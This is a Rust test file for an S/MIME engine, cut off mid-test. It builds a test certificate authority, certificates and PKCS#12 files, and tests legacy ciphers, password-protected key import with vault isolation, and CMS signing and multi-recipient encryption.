//! Comprehensive unit and interoperability tests for the built-in Rust S/MIME engine.

use super::asn1::{
    Asn1Reader, der_algorithm_identifier, der_bit_string, der_bool, der_context_explicit,
    der_context_implicit_constructed, der_context_implicit_primitive, der_ia5_string,
    der_integer_u64, der_integer_unsigned, der_null, der_octet_string, der_oid_str, der_sequence,
    der_set_of, der_time, der_utf8_string, oid,
};
use super::cms_ops::{
    CmsDecodeOutcome, cms_encrypt, cms_sign_detached, open_cms_content_info,
    wrap_smime_enveloped_entity, wrap_smime_signed_entity,
};
use super::legacy_ciphers::{
    decrypt_3des_cbc, decrypt_rc2_cbc, encrypt_3des_cbc_for_test, encrypt_rc2_cbc_for_test,
};
use super::pkcs12::{parse_pkcs12, pkcs12_kdf};
use super::trust::{
    CertPurpose, ChainSearch, ChainTrustOutcome, TrustContext, collect_ordered_intermediates,
    inspect_os_chain_cas, verify_certificate,
};
use super::x509::{ParsedCert, rfc822_constraint_matches};
use super::{BuiltinSmimeBackend, SmimeBackend, import_pkcs12, import_public_certificates, store};
use crate::accounts::credentials::{CredentialStore, Slot};
use crate::config::Paths;
use crate::db::migrations;
use crate::error::{CoreError, Result};
use crate::mail_security::types::{
    CertificateTrustState, EncryptionState, OutgoingSecurityPlan, SecurityProtocol, SignatureState,
};
use crate::models::Address;
use aws_lc_rs::{
    aead::{AES_256_GCM, Aad, LessSafeKey, Nonce, UnboundKey},
    cipher::{AES_128, AES_256, PaddedBlockEncryptingKey, UnboundCipherKey},
    digest,
    encoding::{AsDer, Pkcs8V1Der, PublicKeyX509Der},
    hmac, pbkdf2,
    rand::SystemRandom,
    rsa::{
        self, KeySize, OAEP_SHA256_MGF1SHA256, OaepPublicEncryptingKey, PrivateDecryptingKey,
        PublicEncryptingKey,
    },
    signature::{self, EcdsaKeyPair, KeyPair as _},
};
use flate2::{Compression, write::ZlibEncoder};
use rusqlite::Connection;
use std::collections::{HashMap, HashSet};
use std::io::Write as _;
use std::num::NonZeroU32;
use std::sync::Mutex;
use zeroize::Zeroizing;

// ---------------------------------------------------------------------------
// Test Helpers: In-memory CredentialStore, SQLite DB, X.509 & PKCS#12 Builders
// ---------------------------------------------------------------------------

#[derive(Default)]
struct MemoryCreds(Mutex<HashMap<(i64, String), String>>);

impl CredentialStore for MemoryCreds {
    fn store(&self, account_id: i64, slot: Slot, secret: &str) -> Result<()> {
        self.0
            .lock()
            .unwrap()
            .insert((account_id, slot.key().into_owned()), secret.to_owned());
        Ok(())
    }
    fn load(&self, account_id: i64, slot: Slot) -> Result<String> {
        self.0
            .lock()
            .unwrap()
            .get(&(account_id, slot.key().into_owned()))
            .cloned()
            .ok_or_else(|| CoreError::Auth("no stored credential".into()))
    }
    fn delete(&self, account_id: i64, slot: Slot) -> Result<()> {
        self.0
            .lock()
            .unwrap()
            .remove(&(account_id, slot.key().into_owned()));
        Ok(())
    }
    fn delete_all(&self, account_id: i64) -> Result<()> {
        self.0.lock().unwrap().retain(|(id, _), _| *id != account_id);
        Ok(())
    }
}

fn test_db() -> Connection {
    let mut conn = Connection::open_in_memory().unwrap();
    migrations::run(&mut conn).unwrap();
    conn
}

fn test_paths(dir: &tempfile::TempDir) -> Paths {
    Paths {
        data_dir: dir.path().join("data"),
        cache_dir: dir.path().join("cache"),
    }
}

#[derive(Clone)]
enum TestKey {
    Rsa {
        pkcs8: Vec<u8>,
        spki: Vec<u8>,
    },
    Ec {
        curve_oid: &'static str,
        pkcs8: Vec<u8>,
        spki: Vec<u8>,
    },
}

impl TestKey {
    fn generate_rsa() -> Self {
        let priv_key = PrivateDecryptingKey::generate(KeySize::Rsa2048).unwrap();
        let pkcs8 = AsDer::<Pkcs8V1Der>::as_der(&priv_key).unwrap().as_ref().to_vec();
        let spki = AsDer::<PublicKeyX509Der>::as_der(&priv_key.public_key())
            .unwrap()
            .as_ref()
            .to_vec();
        Self::Rsa { pkcs8, spki }
    }

    fn generate_ec(curve_oid: &'static str) -> Self {
        let alg = match curve_oid {
            oid::SECP256R1 => &signature::ECDSA_P256_SHA256_ASN1_SIGNING,
            oid::SECP384R1 => &signature::ECDSA_P384_SHA384_ASN1_SIGNING,
            _ => panic!("unsupported test curve"),
        };
        let pkcs8 = EcdsaKeyPair::generate_pkcs8(alg, &SystemRandom::new())
            .unwrap()
            .as_ref()
            .to_vec();
        let kp = EcdsaKeyPair::from_pkcs8(alg, &pkcs8).unwrap();
        let pub_bytes = kp.public_key().as_ref();
        let alg_id = der_algorithm_identifier(oid::EC_PUBLIC_KEY, Some(&der_oid_str(curve_oid).unwrap())).unwrap();
        let spki = der_sequence(&[&alg_id, &der_bit_string(pub_bytes, 0)]);
        Self::Ec {
            curve_oid,
            pkcs8,
            spki,
        }
    }

    fn pkcs8(&self) -> &[u8] {
        match self {
            Self::Rsa { pkcs8, .. } | Self::Ec { pkcs8, .. } => pkcs8,
        }
    }

    fn spki(&self) -> &[u8] {
        match self {
            Self::Rsa { spki, .. } | Self::Ec { spki, .. } => spki,
        }
    }

    fn sign_tbs(&self, tbs: &[u8]) -> (Vec<u8>, Vec<u8>) {
        let rng = SystemRandom::new();
        match self {
            Self::Rsa { pkcs8, .. } => {
                let kp = rsa::KeyPair::from_pkcs8(pkcs8).unwrap();
                let mut sig = vec![0u8; kp.public_modulus_len()];
                kp.sign(&signature::RSA_PKCS1_SHA256, &rng, tbs, &mut sig).unwrap();
                let alg_id = der_algorithm_identifier(oid::SHA256_WITH_RSA, Some(&der_null())).unwrap();
                (alg_id, sig)
            }
            Self::Ec { curve_oid, pkcs8, .. } => {
                let (alg, sig_oid) = match *curve_oid {
                    oid::SECP256R1 => (&signature::ECDSA_P256_SHA256_ASN1_SIGNING, oid::ECDSA_WITH_SHA256),
                    oid::SECP384R1 => (&signature::ECDSA_P384_SHA384_ASN1_SIGNING, oid::ECDSA_WITH_SHA384),
                    _ => unreachable!(),
                };
                let kp = EcdsaKeyPair::from_pkcs8(alg, pkcs8).unwrap();
                let sig = kp.sign(&rng, tbs).unwrap().as_ref().to_vec();
                let alg_id = der_algorithm_identifier(sig_oid, None).unwrap();
                (alg_id, sig)
            }
        }
    }
}

struct CertSpec<'a> {
    cn: &'a str,
    org: &'a str,
    subject_email: Option<&'a str>,
    san_emails: &'a [&'a str],
    smtp_utf8_emails: &'a [&'a str],
    serial: u64,
    not_before: i64,
    not_after: i64,
    is_ca: bool,
    path_len: Option<u64>,
    key_usage_bits: Option<u8>, // bit 7 = digitalSignature, 6 = contentCommitment, 5 = keyEncipherment, 3 = keyAgreement, 2 = keyCertSign
    eku_oids: Option<&'a [&'a str]>,
    permitted_rfc822: &'a [&'a str],
    excluded_rfc822: &'a [&'a str],
}

fn encode_dn(cn: &str, org: &str, email: Option<&str>) -> Vec<u8> {
    let mut rdns: Vec<Vec<u8>> = Vec::new();
    if !org.is_empty() {
        let atv = der_sequence(&[&der_oid_str(oid::ORG).unwrap(), &der_utf8_string(org)]);
        rdns.push(der_set_of(vec![atv]));
    }
    if !cn.is_empty() {
        let atv = der_sequence(&[&der_oid_str(oid::CN).unwrap(), &der_utf8_string(cn)]);
        rdns.push(der_set_of(vec![atv]));
    }
    if let Some(em) = email {
        let atv = der_sequence(&[&der_oid_str(oid::EMAIL_ADDRESS).unwrap(), &der_ia5_string(em)]);
        rdns.push(der_set_of(vec![atv]));
    }
    let refs: Vec<&[u8]> = rdns.iter().map(Vec::as_slice).collect();
    der_sequence(&refs)
}

fn build_test_cert(
    spec: &CertSpec<'_>,
    subject_key: &TestKey,
    issuer: Option<(&ParsedCert, &TestKey)>,
) -> ParsedCert {
    let subject_dn = encode_dn(spec.cn, spec.org, spec.subject_email);
    let (issuer_dn, signing_key) = match issuer {
        Some((ic, ik)) => (ic.subject_der.clone(), ik),
        None => (subject_dn.clone(), subject_key),
    };
    let (sig_alg_id, _) = signing_key.sign_tbs(b"probe");

    let mut exts: Vec<Vec<u8>> = Vec::new();
    // BasicConstraints
    {
        let mut bc_items: Vec<Vec<u8>> = Vec::new();
        if spec.is_ca {
            bc_items.push(der_bool(true));
            if let Some(pl) = spec.path_len {
                bc_items.push(der_integer_u64(pl));
            }
        }
        let bc_refs: Vec<&[u8]> = bc_items.iter().map(Vec::as_slice).collect();
        let bc_val = der_sequence(&bc_refs);
        exts.push(der_sequence(&[
            &der_oid_str(oid::EXT_BASIC_CONSTRAINTS).unwrap(),
            &der_bool(true),
            &der_octet_string(&bc_val),
        ]));
    }
    if let Some(bits) = spec.key_usage_bits {
        let ku_val = der_bit_string(&[bits], 0);
        exts.push(der_sequence(&[
            &der_oid_str(oid::EXT_KEY_USAGE).unwrap(),
            &der_bool(true),
            &der_octet_string(&ku_val),
        ]));
    }
    if let Some(ekus) = spec.eku_oids {
        let items: Vec<Vec<u8>> = ekus.iter().map(|o| der_oid_str(o).unwrap()).collect();
        let refs: Vec<&[u8]> = items.iter().map(Vec::as_slice).collect();
        let eku_val = der_sequence(&refs);
        exts.push(der_sequence(&[
            &der_oid_str(oid::EXT_EXT_KEY_USAGE).unwrap(),
            &der_octet_string(&eku_val),
        ]));
    }
    if !spec.san_emails.is_empty() || !spec.smtp_utf8_emails.is_empty() {
        let mut names = Vec::new();
        for email in spec.san_emails {
            names.push(der_context_implicit_primitive(1, email.as_bytes()));
        }
        for email in spec.smtp_utf8_emails {
            let other = der_sequence(&[
                &der_oid_str(oid::ON_SMTP_UTF8_MAILBOX).unwrap(),
                &der_context_explicit(0, &der_utf8_string(email)),
            ]);
            let mut tagged = other;
            tagged[0] = 0xA0;
            names.push(tagged);
        }
        let refs: Vec<&[u8]> = names.iter().map(Vec::as_slice).collect();
        let san_val = der_sequence(&refs);
        exts.push(der_sequence(&[
            &der_oid_str(oid::EXT_SUBJECT_ALT_NAME).unwrap(),
            &der_octet_string(&san_val),
        ]));
    }
    if !spec.permitted_rfc822.is_empty() || !spec.excluded_rfc822.is_empty() {
        let mut nc_fields = Vec::new();
        if !spec.permitted_rfc822.is_empty() {
            let mut subtrees = Vec::new();
            for c in spec.permitted_rfc822 {
                let gs = der_sequence(&[&der_context_implicit_primitive(1, c.as_bytes())]);
                subtrees.extend_from_slice(&gs);
            }
            nc_fields.push(der_context_implicit_constructed(0, &subtrees));
        }
        if !spec.excluded_rfc822.is_empty() {
            let mut subtrees = Vec::new();
            for c in spec.excluded_rfc822 {
                let gs = der_sequence(&[&der_context_implicit_primitive(1, c.as_bytes())]);
                subtrees.extend_from_slice(&gs);
            }
            nc_fields.push(der_context_implicit_constructed(1, &subtrees));
        }
        let refs: Vec<&[u8]> = nc_fields.iter().map(Vec::as_slice).collect();
        let nc_val = der_sequence(&refs);
        exts.push(der_sequence(&[
            &der_oid_str(oid::EXT_NAME_CONSTRAINTS).unwrap(),
            &der_bool(true),
            &der_octet_string(&nc_val),
        ]));
    }
    // SubjectKeyIdentifier (SHA-1 of SPKI)
    let ski = digest::digest(&digest::SHA1_FOR_LEGACY_USE_ONLY, subject_key.spki());
    exts.push(der_sequence(&[
        &der_oid_str(oid::EXT_SUBJECT_KEY_ID).unwrap(),
        &der_octet_string(&der_octet_string(ski.as_ref())),
    ]));

    let ext_refs: Vec<&[u8]> = exts.iter().map(Vec::as_slice).collect();
    let exts_seq = der_sequence(&ext_refs);
    let exts_wrapped = der_context_explicit(3, &exts_seq);

    let version = der_context_explicit(0, &der_integer_u64(2)); // v3
    let serial = der_integer_u64(spec.serial);
    let validity = der_sequence(&[
        &der_time(spec.not_before).unwrap(),
        &der_time(spec.not_after).unwrap(),
    ]);

    let tbs = der_sequence(&[
        &version,
        &serial,
        &sig_alg_id,
        &issuer_dn,
        &validity,
        &subject_dn,
        subject_key.spki(),
        &exts_wrapped,
    ]);
    let (sig_alg_final, sig_bytes) = signing_key.sign_tbs(&tbs);
    let cert_der = der_sequence(&[&tbs, &sig_alg_final, &der_bit_string(&sig_bytes, 0)]);
    ParsedCert::from_der(&cert_der).unwrap()
}

fn build_test_p12(
    entries: &[(&ParsedCert, &[u8])],
    extra_certs: &[&ParsedCert],
    password: &str,
    legacy_pbes1: bool,
) -> Vec<u8> {
    let salt = b"0123456789abcdef";
    let iterations = 1000u32;

    let mut key_bags = Vec::new();
    for (_, pkcs8) in entries {
        let epki = if legacy_pbes1 {
            let key = pkcs12_kdf(&digest::SHA1_FOR_LEGACY_USE_ONLY, 20, 64, 1, password, false, salt, iterations, 24);
            let iv = pkcs12_kdf(&digest::SHA1_FOR_LEGACY_USE_ONLY, 20, 64, 2, password, false, salt, iterations, 8);
            let ct = encrypt_3des_cbc_for_test(&key, &iv, pkcs8);
            let pbe_params = der_sequence(&[&der_octet_string(salt), &der_integer_u64(u64::from(iterations))]);
            let alg = der_algorithm_identifier(oid::PBE_SHA1_3DES_CBC, Some(&pbe_params)).unwrap();
            der_sequence(&[&alg, &der_octet_string(&ct)])
        } else {
            let mut key = [0u8; 32];
            pbkdf2::derive(
                pbkdf2::PBKDF2_HMAC_SHA256,
                NonZeroU32::new(iterations).unwrap(),
                salt,
                password.as_bytes(),
                &mut key,
            );
            let unbound = UnboundCipherKey::new(&AES_256, &key).unwrap();
            let enc = PaddedBlockEncryptingKey::cbc_pkcs7(unbound).unwrap();
            let mut ct = pkcs8.to_vec();
            let ctx = enc.encrypt(&mut ct).unwrap();
            let iv = match ctx {
                aws_lc_rs::cipher::DecryptionContext::Iv128(v) => v.as_ref().to_vec(),
                _ => unreachable!(),
            };
            let prf = der_algorithm_identifier(oid::HMAC_WITH_SHA256, Some(&der_null())).unwrap();
            let kdf_params = der_sequence(&[
                &der_octet_string(salt),
                &der_integer_u64(u64::from(iterations)),
                &prf,
            ]);
            let kdf = der_algorithm_identifier(oid::PBKDF2, Some(&kdf_params)).unwrap();
            let enc_alg = der_algorithm_identifier(oid::AES256_CBC, Some(&der_octet_string(&iv))).unwrap();
            let pbes2_params = der_sequence(&[&kdf, &enc_alg]);
            let alg = der_algorithm_identifier(oid::PBES2, Some(&pbes2_params)).unwrap();
            der_sequence(&[&alg, &der_octet_string(&ct)])
        };
        key_bags.push(der_sequence(&[
            &der_oid_str(oid::PKCS12_SHROUDED_KEY_BAG).unwrap(),
            &der_context_explicit(0, &epki),
        ]));
    }

    let mut cert_bags = Vec::new();
    for (cert, _) in entries {
        let cb = der_sequence(&[
            &der_oid_str(oid::PKCS12_X509_CERT_TYPE).unwrap(),
            &der_context_explicit(0, &der_octet_string(&cert.der)),
        ]);
        cert_bags.push(der_sequence(&[
            &der_oid_str(oid::PKCS12_CERT_BAG).unwrap(),
            &der_context_explicit(0, &cb),
        ]));
    }
    for cert in extra_certs {
        let cb = der_sequence(&[
            &der_oid_str(oid::PKCS12_X509_CERT_TYPE).unwrap(),
            &der_context_explicit(0, &der_octet_string(&cert.der)),
        ]);
        cert_bags.push(der_sequence(&[
            &der_oid_str(oid::PKCS12_CERT_BAG).unwrap(),
            &der_context_explicit(0, &cb),
        ]));
    }

    let key_refs: Vec<&[u8]> = key_bags.iter().map(Vec::as_slice).collect();
    let key_safe = der_sequence(&key_refs);
    let key_ci = der_sequence(&[
        &der_oid_str(oid::DATA).unwrap(),
        &der_context_explicit(0, &der_octet_string(&key_safe)),
    ]);

    let cert_refs: Vec<&[u8]> = cert_bags.iter().map(Vec::as_slice).collect();
    let cert_safe = der_sequence(&cert_refs);
    let cert_ci = if legacy_pbes1 {
        let key = pkcs12_kdf(&digest::SHA1_FOR_LEGACY_USE_ONLY, 20, 64, 1, password, false, salt, iterations, 5);
        let iv = pkcs12_kdf(&digest::SHA1_FOR_LEGACY_USE_ONLY, 20, 64, 2, password, false, salt, iterations, 8);
        let ct = encrypt_rc2_cbc_for_test(&key, 40, &iv, &cert_safe);
        let pbe_params = der_sequence(&[&der_octet_string(salt), &der_integer_u64(u64::from(iterations))]);
        let alg = der_algorithm_identifier(oid::PBE_SHA1_RC2_40_CBC, Some(&pbe_params)).unwrap();
        let eci = der_sequence(&[
            &der_oid_str(oid::DATA).unwrap(),
            &alg,
            &der_context_implicit_primitive(0, &ct),
        ]);
        let enc_data = der_sequence(&[&der_integer_u64(0), &eci]);
        der_sequence(&[
            &der_oid_str(oid::ENCRYPTED_DATA).unwrap(),
            &der_context_explicit(0, &enc_data),
        ])
    } else {
        der_sequence(&[
            &der_oid_str(oid::DATA).unwrap(),
            &der_context_explicit(0, &der_octet_string(&cert_safe)),
        ])
    };

    let auth_safe_bytes = der_sequence(&[&key_ci, &cert_ci]);
    let auth_safe_ci = der_sequence(&[
        &der_oid_str(oid::DATA).unwrap(),
        &der_context_explicit(0, &der_octet_string(&auth_safe_bytes)),
    ]);

    // MAC
    let (mac_oid, hash_alg, hmac_alg, u, v) = if legacy_pbes1 {
        (oid::SHA1, &digest::SHA1_FOR_LEGACY_USE_ONLY, hmac::HMAC_SHA1_FOR_LEGACY_USE_ONLY, 20, 64)
    } else {
        (oid::SHA256, &digest::SHA256, hmac::HMAC_SHA256, 32, 64)
    };
    let mac_key = pkcs12_kdf(hash_alg, u, v, 3, password, false, salt, iterations, u);
    let tag = hmac::sign(&hmac::Key::new(hmac_alg, &mac_key), &auth_safe_bytes);
    let digest_info = der_sequence(&[
        &der_algorithm_identifier(mac_oid, Some(&der_null())).unwrap(),
        &der_octet_string(tag.as_ref()),
    ]);
    let mac_data = der_sequence(&[
        &digest_info,
        &der_octet_string(salt),
        &der_integer_u64(u64::from(iterations)),
    ]);

    der_sequence(&[&der_integer_u64(3), &auth_safe_ci, &mac_data])
}

/// Build a complete test PKI: Root CA -> Intermediate CA (no EKU!) -> Leaf certs.
struct TestPki {
    now: i64,
    root_cert: ParsedCert,
    #[allow(dead_code)]
    root_key: TestKey,
    inter_cert: ParsedCert,
    inter_key: TestKey,
}

impl TestPki {
    fn new() -> Self {
        Self::at(chrono::Utc::now().timestamp())
    }

    fn at(now: i64) -> Self {
        let root_key = TestKey::generate_rsa();
        let root_cert = build_test_cert(
            &CertSpec {
                cn: "Corp S/MIME Root CA",
                org: "Example Corp",
                subject_email: None,
                san_emails: &[],
                smtp_utf8_emails: &[],
                serial: 1,
                not_before: now - 86_400 * 365,
                not_after: now + 86_400 * 3650,
                is_ca: true,
                path_len: Some(1),
                key_usage_bits: Some(0x04 | 0x02), // keyCertSign | cRLSign
                eku_oids: None,
                permitted_rfc822: &[],
                excluded_rfc822: &[],
            },
            &root_key,
            None,
        );
        // Intermediate CA intentionally omits EKU (valid per RFC 5280, rejected by rustls-webpki!)
        let inter_key = TestKey::generate_rsa();
        let inter_cert = build_test_cert(
            &CertSpec {
                cn: "Corp S/MIME Issuing CA",
                org: "Example Corp",
                subject_email: None,
                san_emails: &[],
                smtp_utf8_emails: &[],
                serial: 2,
                not_before: now - 86_400 * 180,
                not_after: now + 86_400 * 1825,
                is_ca: true,
                path_len: Some(0),
                key_usage_bits: Some(0x04),
                eku_oids: None,
                permitted_rfc822: &[],
                excluded_rfc822: &[],
            },
            &inter_key,
            Some((&root_cert, &root_key)),
        );
        Self {
            now,
            root_cert,
            root_key,
            inter_cert,
            inter_key,
        }
    }

    fn issue_rsa_leaf(&self, cn: &str, email: &str, serial: u64, ku: u8) -> (ParsedCert, TestKey) {
        let key = TestKey::generate_rsa();
        let cert = build_test_cert(
            &CertSpec {
                cn,
                org: "Example Corp",
                subject_email: None,
                san_emails: &[email],
                smtp_utf8_emails: &[],
                serial,
                not_before: self.now - 3600,
                not_after: self.now + 86_400 * 365,
                is_ca: false,
                path_len: None,
                key_usage_bits: Some(ku),
                eku_oids: Some(&[oid::EKU_EMAIL_PROTECTION]),
                permitted_rfc822: &[],
                excluded_rfc822: &[],
            },
            &key,
            Some((&self.inter_cert, &self.inter_key)),
        );
        (cert, key)
    }

    fn issue_ec_leaf(&self, cn: &str, email: &str, serial: u64, curve: &'static str) -> (ParsedCert, TestKey) {
        let key = TestKey::generate_ec(curve);
        let cert = build_test_cert(
            &CertSpec {
                cn,
                org: "Example Corp",
                subject_email: None,
                san_emails: &[email],
                smtp_utf8_emails: &[],
                serial,
                not_before: self.now - 3600,
                not_after: self.now + 86_400 * 365,
                is_ca: false,
                path_len: None,
                key_usage_bits: Some(0x80 | 0x08), // digitalSignature | keyAgreement
                eku_oids: Some(&[oid::EKU_EMAIL_PROTECTION]),
                permitted_rfc822: &[],
                excluded_rfc822: &[],
            },
            &key,
            Some((&self.inter_cert, &self.inter_key)),
        );
        (cert, key)
    }
}

// ---------------------------------------------------------------------------
// 1. Legacy Cipher KATs (3DES-CBC & RC2-CBC RFC 2268)
// ---------------------------------------------------------------------------

#[test]
fn legacy_3des_and_rc2_roundtrip_and_rfc2268_vectors() {
    // 3DES-CBC round-trip
    let key24 = b"0123456789abcdef01234567";
    let iv8 = b"12345678";
    let msg = b"Legacy 3DES S/MIME test message payload!";
    let ct = encrypt_3des_cbc_for_test(key24, iv8, msg);
    let pt = decrypt_3des_cbc(key24, iv8, &ct).unwrap();
    assert_eq!(pt, msg);
    assert!(decrypt_3des_cbc(b"wrongkey89abcdef01234567", iv8, &ct).is_err());

    // RFC 2268 Section 6 Test Vector #1: 64-bit effective key (all zeros)
    // Plaintext 0000000000000000 -> Ciphertext ebb773f993278eff
    let zero_key = [0u8; 8];
    let zero_iv = [0u8; 8];
    let ct_rc2 = encrypt_rc2_cbc_for_test(&zero_key, 63, &zero_iv, &[0u8; 8]);
    assert_eq!(&ct_rc2[..8], &[0xeb, 0xb7, 0x73, 0xf9, 0x93, 0x27, 0x8e, 0xff]);
    let pt_rc2 = decrypt_rc2_cbc(&zero_key, 63, &zero_iv, &ct_rc2).unwrap();
    assert_eq!(pt_rc2, &[0u8; 8]);

    // 40-bit RC2-CBC (legacy PKCS#12)
    let key5 = [0x01, 0x23, 0x45, 0x67, 0x89];
    let ct40 = encrypt_rc2_cbc_for_test(&key5, 40, iv8, msg);
    let pt40 = decrypt_rc2_cbc(&key5, 40, iv8, &ct40).unwrap();
    assert_eq!(pt40, msg);
}

// ---------------------------------------------------------------------------
// 2. PKCS#12 Import (PBES2, Legacy PBES1, Dual-Cert, Wrong Passphrase, Size Cap, Vault)
// ---------------------------------------------------------------------------

#[test]
fn pkcs12_modern_legacy_dual_cert_and_vault_isolation() {
    let pki = TestPki::new();
    let (sign_cert, sign_key) = pki.issue_rsa_leaf("Alice Sign", "alice@example.org", 10, 0x80);
    let (enc_cert, enc_key) = pki.issue_rsa_leaf("Alice Enc", "alice@example.org", 11, 0x20);

    // Modern PBES2 dual-cert .p12 + intermediate CA
    let p12_modern = build_test_p12(
        &[(&sign_cert, sign_key.pkcs8()), (&enc_cert, enc_key.pkcs8())],
        &[&pki.inter_cert],
        "s3cr3t-pass!",
        false,
    );
    assert!(parse_pkcs12(&p12_modern, "wrong-pass").is_err());

    let parsed = parse_pkcs12(&p12_modern, "s3cr3t-pass!").unwrap();
    assert_eq!(parsed.entries.len(), 2);
    assert_eq!(parsed.extra_certs.len(), 1);
    assert!(parsed.entries.iter().any(|e| e.cert.can_sign() && !e.cert.can_encrypt()));
    assert!(parsed.entries.iter().any(|e| e.cert.can_encrypt() && !e.cert.can_sign()));

    // Legacy PBES1 (3DES + RC2-40 + HMAC-SHA1) .p12
    let p12_legacy = build_test_p12(
        &[(&sign_cert, sign_key.pkcs8())],
        &[&pki.inter_cert],
        "legacy-pw",
        true,
    );
    assert!(parse_pkcs12(&p12_legacy, "bad").is_err());
    let parsed_legacy = parse_pkcs12(&p12_legacy, "legacy-pw").unwrap();
    assert_eq!(parsed_legacy.entries.len(), 1);
    assert_eq!(parsed_legacy.entries[0].cert.sha256_fpr, sign_cert.sha256_fpr);

    // 1 MiB size cap enforced
    let huge = vec![0x30u8; 1024 * 1024 + 1];
    assert!(parse_pkcs12(&huge, "x").is_err());

    // Sealed vault + SQLite isolation check: zero private key bytes in SQLite!
    let dir = tempfile::tempdir().unwrap();
    let paths = test_paths(&dir);
    let creds = MemoryCreds::default();
    let conn = test_db();

    let summary = import_pkcs12(&conn, &paths, &creds, &p12_modern, "s3cr3t-pass!", pki.now).unwrap();
    assert_eq!(summary.personal_imported, 2);
    assert_eq!(summary.ca_imported, 1);
    assert_eq!(summary.matched_emails, vec!["alice@example.org"]);

    // Verify private keys load cleanly from sealed vault
    let loaded_sign = store::vault_load_key(&paths, &creds, &sign_cert.sha256_fpr)
        .unwrap()
        .unwrap();
    assert_eq!(loaded_sign.as_slice(), sign_key.pkcs8());
    let loaded_enc = store::vault_load_key(&paths, &creds, &enc_cert.sha256_fpr)
        .unwrap()
        .unwrap();
    assert_eq!(loaded_enc.as_slice(), enc_key.pkcs8());

    // Confirm raw sealed file on disk does not contain plaintext private key bytes
    let sealed_disk = std::fs::read(paths.data_dir.join("smime-keys.sealed")).unwrap();
    assert!(!sealed_disk.windows(32).any(|w| w == &sign_key.pkcs8()[..32]));

    // Confirm SQLite contains ZERO private key material
    let mut stmt = conn.prepare("SELECT der FROM smime_certificates").unwrap();
    let blobs: Vec<Vec<u8>> = stmt
        .query_map([], |r| r.get(0))
        .unwrap()
        .map(std::result::Result::unwrap)
        .collect();
    for blob in &blobs {
        assert!(!blob.windows(32).any(|w| w == &sign_key.pkcs8()[..32]));
        assert!(!blob.windows(32).any(|w| w == &enc_key.pkcs8()[..32]));
    }
}

// ---------------------------------------------------------------------------
// 3. CMS Signing, Encryption, BER Indefinite-Length, AuthEnvelopedData,
//    OAEP, ECDH P-256/P-384, CompressedData, 3DES-CBC & Negative Security Cases
// ---------------------------------------------------------------------------

#[test]
fn cms_ber_indefinite_length_opaque_signed_and_crlf_fallback() {
    let pki = TestPki::new();
    let (alice_cert, alice_key) = pki.issue_rsa_leaf("Alice", "alice@example.org", 20, 0x80 | 0x20);

    let inner = b"Content-Type: text/plain; charset=utf-8\r\n\r\nHello BER & S/MIME!\r\n";
    let (cms_der, micalg) = cms_sign_detached(
        inner,
        &alice_cert,
        alice_key.pkcs8(),
        std::slice::from_ref(&pki.inter_cert),
        pki.now,
    )
    .unwrap();
    assert_eq!(micalg, "sha-256");

    // 1. Verify clearsigned with CRLF -> LF storage normalization fallback
    let bare_lf_inner = b"Content-Type: text/plain; charset=utf-8\n\nHello BER & S/MIME!\n";
    let res = open_cms_content_info(&cms_der, Some(bare_lf_inner), &[], &[]).unwrap();
    assert!(matches!(res, CmsDecodeOutcome::Signed(_)));

    // 2. Construct an indefinite-length BER opaque SignedData with chunked constructed OCTET STRING (0x24)
    let mut r = Asn1Reader::new(&cms_der);
    let mut ci = r.read_sequence().unwrap();
    let _oid = ci.read_oid().unwrap();
    let ctx = ci.read_tlv().unwrap();
    let mut sd_r = ctx.reader(2).read_sequence().unwrap();
    let ver = sd_r.read_tlv().unwrap().raw_tlv.to_vec();
    let digests = sd_r.read_tlv().unwrap().raw_tlv.to_vec();
    let _encap = sd_r.read_tlv().unwrap();
    let certs = sd_r.read_tlv().unwrap().raw_tlv.to_vec();
    let signer_infos = sd_r.read_tlv().unwrap().raw_tlv.to_vec();

    // Build indefinite-length constructed OCTET STRING splitting `inner` in two chunks
    let mut chunked_content = vec![0x24, 0x80];
    chunked_content.extend(der_octet_string(&inner[..15]));
    chunked_content.extend(der_octet_string(&inner[15..]));
    chunked_content.extend([0x00, 0x00]);
    let mut ec_ctx = vec![0xA0, 0x80];
    ec_ctx.extend(&chunked_content);
    ec_ctx.extend([0x00, 0x00]);
    let mut encap_indef = vec![0x30, 0x80];
    encap_indef.extend(der_oid_str(oid::DATA).unwrap());
    encap_indef.extend(&ec_ctx);
    encap_indef.extend([0x00, 0x00]);

    let mut sd_indef = vec![0x30, 0x80];
    sd_indef.extend(&ver);
    sd_indef.extend(&digests);
    sd_indef.extend(&encap_indef);
    sd_indef.extend(&certs);
    sd_indef.extend(&signer_infos);
    sd_indef.extend([0x00, 0x00]);

    let mut ci_indef = vec![0x30, 0x80];
    ci_indef.extend(der_oid_str(oid::SIGNED_DATA).unwrap());
    ci_indef.extend([0xA0, 0x80]);
    ci_indef.extend(&sd_indef);
    ci_indef.extend([0x00, 0x00, 0x00, 0x00]);

    let decoded = open_cms_content_info(&ci_indef, None, &[], &[]).unwrap();
    match decoded {
        CmsDecodeOutcome::Signed(sig) => {
            assert_eq!(sig.signer_cert.sha256_fpr, alice_cert.sha256_fpr);
            assert_eq!(sig.encapsulated_content.as_deref(), Some(inner.as_slice()));
        }
        _ => panic!("expected SignedData"),
    }
}

#[test]
fn cms_encrypt_decrypt_rsa_oaep_ecdh_gcm_3des_and_compressed() {
    let pki = TestPki::new();
    let (rsa_cert, rsa_key) = pki.issue_rsa_leaf("Bob RSA", "bob@example.org", 30, 0x80 | 0x20);
    let (p256_cert, p256_key) = pki.issue_ec_leaf("Carol P256", "carol@example.org", 31, oid::SECP256R1);
    let (p384_cert, p384_key) = pki.issue_ec_leaf("Dave P384", "dave@example.org", 32, oid::SECP384R1);

    let msg = b"Content-Type: text/plain\r\n\r\nTop secret S/MIME body";

    // 1. Multi-recipient EnvelopedData (RSA + ECDH P-256 + ECDH P-384)
    let env = cms_encrypt(msg, &[&rsa_cert, &p256_cert, &p384_cert]).unwrap();
    for (cert, key) in [
        (&rsa_cert, &rsa_key),
        (&p256_cert, &p256_key),
        (&p384_cert, &p384_key),
    ] {
        let out = open_cms_content_info(
            &env,
            None,
            &[(cert.clone(), Zeroizing::new(key.pkcs8().to_vec()))],
            &[],
        )
        .unwrap();
        match out {
            CmsDecodeOutcome::Decrypted(pt) => assert_eq!(pt, msg),
            _ => panic!("expected decrypted content"),
        }
    }

    // 2. RSA-OAEP-SHA256 + AES-128-CBC EnvelopedData
    let cek16 = [0x42u8; 16];
    let pub_key = PublicEncryptingKey::from_der(&rsa_cert.spki_der).unwrap();
    let oaep = OaepPublicEncryptingKey::new(pub_key).unwrap();
    let mut enc_cek = vec![0u8; oaep.ciphertext_size()];
